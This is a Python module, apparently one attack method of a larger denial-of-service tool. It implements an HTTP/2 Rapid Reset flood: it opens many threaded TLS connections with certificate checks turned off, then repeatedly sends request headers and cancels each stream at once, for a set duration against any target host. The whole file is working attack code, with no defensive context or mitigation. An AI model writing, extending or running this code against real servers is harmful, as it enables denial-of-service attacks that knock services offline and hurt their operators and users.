# methods/rapid_reset.py
import socket
import ssl
import threading
import time
import urllib.parse

import h2.config
import h2.connection


def _one_conn(host, port, duration, stats):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    end = time.time() + duration
    tls = None

    try:
        raw = socket.create_connection((host, port), timeout=10)

        if port == 443:
            tls = ctx.wrap_socket(raw, server_hostname=host)
            sock = tls
        else:
            sock = raw

        conn = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=True)
        )
        conn.initiate_connection()
        sock.sendall(conn.data_to_send())

        sid = 1

        while time.time() < end:
            headers = [
                (":method", "GET"),
                (":path", "/"),
                (":scheme", "https" if port == 443 else "http"),
                (":authority", host),
            ]

            try:
                conn.send_headers(sid, headers, end_stream=True)
                conn.reset_stream(sid, error_code=0x8)
                sock.sendall(conn.data_to_send())
                stats.hit(ok=True)
            except Exception:
                stats.hit(ok=False)
                break

            sid += 2
            if sid > 2**31 - 1:
                sid = 1

    except Exception:
        stats.hit(ok=False)

    finally:
        try:
            if tls is not None:
                tls.close()
            elif "raw" in locals():
                raw.close()
        except Exception:
            pass


def rapid_reset(target, port, duration, connections, stats):
    if "://" in target:
        host = urllib.parse.urlparse(target).hostname
    else:
        host = target

    port = int(port) if port else 443

    threads = []

    for _ in range(connections):
        t = threading.Thread(
            target=_one_conn,
            args=(host, port, duration, stats),
            daemon=True,
        )
        t.start()
        threads.append(t)

    for t in threads:
        t.join(timeout=duration + 5)